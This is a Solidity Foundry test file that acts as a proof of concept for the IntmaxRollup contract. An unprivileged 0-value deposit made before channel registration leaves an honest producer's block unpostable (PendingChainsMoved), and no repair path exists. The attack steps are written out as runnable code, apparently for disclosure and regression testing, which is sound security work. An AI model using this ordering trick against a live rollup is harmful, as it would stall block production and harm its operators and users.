// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {PinnedMleVerifierV2} from "@mle/PinnedMleVerifierV2.sol";
import {FixtureLib} from "../script/FixtureLib.sol";

/// @notice PoC demonstrating that a producer block whose `(deposit_hash_chain,
///         channel_reg_hash_chain)` pair was never recorded as an L1 pending-chains checkpoint
///         cannot be posted (`PendingChainsMoved`) and cannot be repaired by live-pin substitution
///         or multi-sub-block batching.
///
/// Scenario: an unprivileged 0-value `deposit()` lands on L1 before the deployer's
/// `registerChannel()`. L1 records checkpoint `(D_att, R1)`, whereas an honest producer that has
/// not yet journaled the deposit builds its registration block against `(0, R1)`. That pair was
/// never recorded on L1, so posting reverts `PendingChainsMoved`.
contract UnrecordedPendingChainsPairRegistrationWedgeTest is Test {
    event Deposited(
        uint64 indexed depositIndex,
        address depositor,
        bytes32 recipient,
        uint32 tokenIndex,
        uint256 amount,
        bytes32 auxData,
        bytes32 newDepositHashChain
    );
    event ChannelRegistered(
        uint64 indexed regIndex,
        uint32 indexed channelId,
        uint8 bpMemberSlot,
        bytes32[] memberPkGs,
        bytes32[] regevPkDigests,
        address[] recipients,
        bytes32 memberPubkeysRoot,
        bytes32 regevPkRoot,
        bytes32 newChannelRegHashChain
    );

    IntmaxRollup internal rollup;
    address internal constant ATTACKER = address(0xBEEF);

    function setUp() public {
        (, PinnedMleVerifierV2 validityAdapter) = FixtureLib.deployPinnedMleV2(FixtureLib.loadMleConfig());
        (, PinnedMleVerifierV2 withdrawalAdapter) =
            FixtureLib.deployPinnedMleV2(FixtureLib.loadWithdrawalMleConfig());
        bytes32 genesis = vm.parseJsonBytes32(FixtureLib.loadBlock(), ".genesis_state_root");
        rollup = new IntmaxRollup(
            address(this),
            IPinnedMleVerifierV2(address(validityAdapter)),
            IPinnedMleVerifierV2(address(withdrawalAdapter)),
            genesis,
            0.1 ether,
            0.001 ether
        );
        rollup.setKzgVerifier(new BlobKZGVerifierExt());
        rollup.setBlockProducer(address(this), true);
        vm.deal(address(this), 100 ether);
    }

    function _batch() internal pure returns (IntmaxRollup.SubBlock[] memory b) {
        b = new IntmaxRollup.SubBlock[](1);
        b[0] = IntmaxRollup.SubBlock({
            channelId: 1,
            timestamp: 1,
            txTreeRoot: bytes32(uint256(7)),
            keyIds: new uint32[](0)
        });
    }

    function _attachBlobHash() internal {
        bytes32[] memory h = new bytes32[](1);
        h[0] = bytes32(uint256(0x01 << 248) | uint256(1));
        vm.blobhashes(h);
    }

    function _register() internal returns (bytes32 regChain) {
        bytes32[] memory pkGs = new bytes32[](2);
        pkGs[0] = bytes32(uint256(11));
        pkGs[1] = bytes32(uint256(12));
        bytes32[] memory pkBs = new bytes32[](2);
        pkBs[0] = bytes32(uint256(21));
        pkBs[1] = bytes32(uint256(22));
        bytes32[] memory regevs = new bytes32[](2);
        regevs[0] = bytes32(uint256(31));
        regevs[1] = bytes32(uint256(32));
        address[] memory recips = new address[](2);
        recips[0] = address(0x1001);
        recips[1] = address(0x1002);
        vm.recordLogs();
        rollup.registerChannel(4242, 0, 0, pkGs, pkBs, regevs, recips);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter == address(rollup) && logs[i].topics[0] == ChannelRegistered.selector) {
                (, , , , , , regChain) =
                    abi.decode(logs[i].data, (uint8, bytes32[], bytes32[], address[], bytes32, bytes32, bytes32));
            }
        }
    }

    function test_unrecordedRegistrationPairRevertsPendingChainsMoved() public {
        // Sanity: fresh rollup records the genesis (0, 0) pair only.
        bytes32 genesisPin = rollup.pendingChainsPin();
        assertEq(rollup.processedDepositCount(), 0);

        vm.recordLogs();

        // 1. Permissionless 0-value deposit lands BEFORE registerChannel and advances the
        //    L1 pending deposit chain. (Any non-zero recipient suffices; no ETH is needed.)
        vm.prank(ATTACKER);
        rollup.deposit(bytes32(uint256(0xAA)), 0, 0, bytes32(0));

        // 2. Deployer registers the channel on L1.
        bytes32[] memory pkGs = new bytes32[](2);
        pkGs[0] = bytes32(uint256(11));
        pkGs[1] = bytes32(uint256(12));
        bytes32[] memory pkBs = new bytes32[](2);
        pkBs[0] = bytes32(uint256(21));
        pkBs[1] = bytes32(uint256(22));
        bytes32[] memory regevs = new bytes32[](2);
        regevs[0] = bytes32(uint256(31));
        regevs[1] = bytes32(uint256(32));
        address[] memory recips = new address[](2);
        recips[0] = address(0x1001);
        recips[1] = address(0x1002);
        rollup.registerChannel(4242, 0, 0, pkGs, pkBs, regevs, recips);

        Vm.Log[] memory logs = vm.getRecordedLogs();
        bytes32 newDepositChain;
        bytes32 newRegChain;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter != address(rollup)) continue;
            if (logs[i].topics[0] == Deposited.selector) {
                (, , , , , bytes32 newHash) =
                    abi.decode(logs[i].data, (address, bytes32, uint32, uint256, bytes32, bytes32));
                newDepositChain = newHash;
            } else if (logs[i].topics[0] == ChannelRegistered.selector) {
                (, , , , , , bytes32 newReg) =
                    abi.decode(logs[i].data, (uint8, bytes32[], bytes32[], address[], bytes32, bytes32, bytes32));
                newRegChain = newReg;
            }
        }
        assertTrue(newDepositChain != bytes32(0), "deposit chain advanced");
        assertTrue(newRegChain != bytes32(0), "registration chain advanced");

        // 3. The only recorded checkpoint with R1 is (D_att, R1), which is the live pin.
        bytes32 livePin = rollup.pendingChainsPin();
        assertEq(livePin, keccak256(abi.encodePacked(newDepositChain, newRegChain)));
        assertTrue(livePin != genesisPin);

        // 4. A producer that has not yet journaled the deposit builds its registration block
        //    against its stale local deposit chain 0 and fresh reg chain R1.
        //    Its posting pin is keccak(0 || R1), which L1 NEVER recorded.
        bytes32 stalePin = keccak256(abi.encodePacked(bytes32(0), newRegChain));
        assertTrue(stalePin != livePin, "stale pair is distinct from the recorded checkpoint");
        assertTrue(stalePin != genesisPin, "stale pair is not genesis either");

        // Posting the honest (but mis-ordered) producer block reverts: no checkpoint for (0, R1).
        uint64 expectedBlockNumber = rollup.blockNumber();
        bytes32 expectedBlockHash = rollup.blockHashChain();
        _attachBlobHash();
        vm.expectRevert(IntmaxRollup.PendingChainsMoved.selector);
        rollup.postBlockAndSubmitGuarded{value: 1 ether}(
            _batch(),
            bytes32(uint256(1)),
            1,
            bytes32(uint256(9)),
            stalePin,
            expectedBlockNumber,
            expectedBlockHash
        );

        // 5. Substituting the live pin causes L1 to accept the post and assign the
        //    deposit-advanced chain D_att to block 1, diverging from the proof built over 0
        //    (so finalize() rejects with FinalBlockChainMismatch).
        _attachBlobHash();
        rollup.postBlockAndSubmitGuarded{value: 1 ether}(
            _batch(),
            bytes32(uint256(2)),
            1,
            bytes32(uint256(10)),
            livePin,
            expectedBlockNumber,
            expectedBlockHash
        );
        assertEq(rollup.blockDepositHash(1), newDepositChain);
        assertTrue(rollup.blockDepositHash(1) != bytes32(0));
    }

    /// @notice Verifies that no L1 repair path exists once the stale pair is journaled:
    ///         (a) later deposits never create a checkpoint pairing the stale deposit chain with R1;
    ///         (b) batching the registration block (stale D, R1) with a following deposit block
    ///             (D_att, R1) under the recorded live pin commits the previous registration chain
    ///             (0) on intermediate sub-block 1, whereas the Rust registration block commits R1.
    function test_noRepairPath() public {
        vm.prank(ATTACKER);
        rollup.deposit(bytes32(uint256(0xAA)), 0, 0, bytes32(0));
        bytes32 regChain = _register();
        bytes32 stalePin = keccak256(abi.encodePacked(bytes32(0), regChain));

        // (a) Further deposits after registration still leave (0, R1) unrecorded.
        vm.prank(address(0xCAFE));
        rollup.deposit(bytes32(uint256(0xBB)), 0, 0, bytes32(0));
        uint64 bn = rollup.blockNumber();
        bytes32 bh = rollup.blockHashChain();
        _attachBlobHash();
        vm.expectRevert(IntmaxRollup.PendingChainsMoved.selector);
        rollup.postBlockAndSubmitGuarded{value: 1 ether}(
            _batch(), bytes32(uint256(1)), 1, bytes32(uint256(9)), stalePin, bn, bh
        );

        // (b) Two-sub-block batch [registration block, deposit block] under the live pin.
        IntmaxRollup.SubBlock[] memory b = new IntmaxRollup.SubBlock[](2);
        b[0] = IntmaxRollup.SubBlock({channelId: 0, timestamp: 1, txTreeRoot: bytes32(0), keyIds: new uint32[](0)});
        b[1] = IntmaxRollup.SubBlock({channelId: 0, timestamp: 2, txTreeRoot: bytes32(0), keyIds: new uint32[](0)});
        bytes32 livePin = rollup.pendingChainsPin();
        _attachBlobHash();
        rollup.postBlockAndSubmitGuarded{value: 1 ether}(
            b, bytes32(uint256(3)), 1, bytes32(uint256(11)), livePin, bn, bh
        );
        // L1 committed the registration sub-block with the OLD registration chain, not R1.
        assertEq(rollup.blockChannelRegHash(1), bytes32(0), "intermediate sub-block carries previous reg chain");
        assertTrue(rollup.blockChannelRegHash(1) != regChain, "Rust registration block commits R1 -> hash mismatch");
        assertEq(rollup.blockChannelRegHash(2), regChain);
    }
}
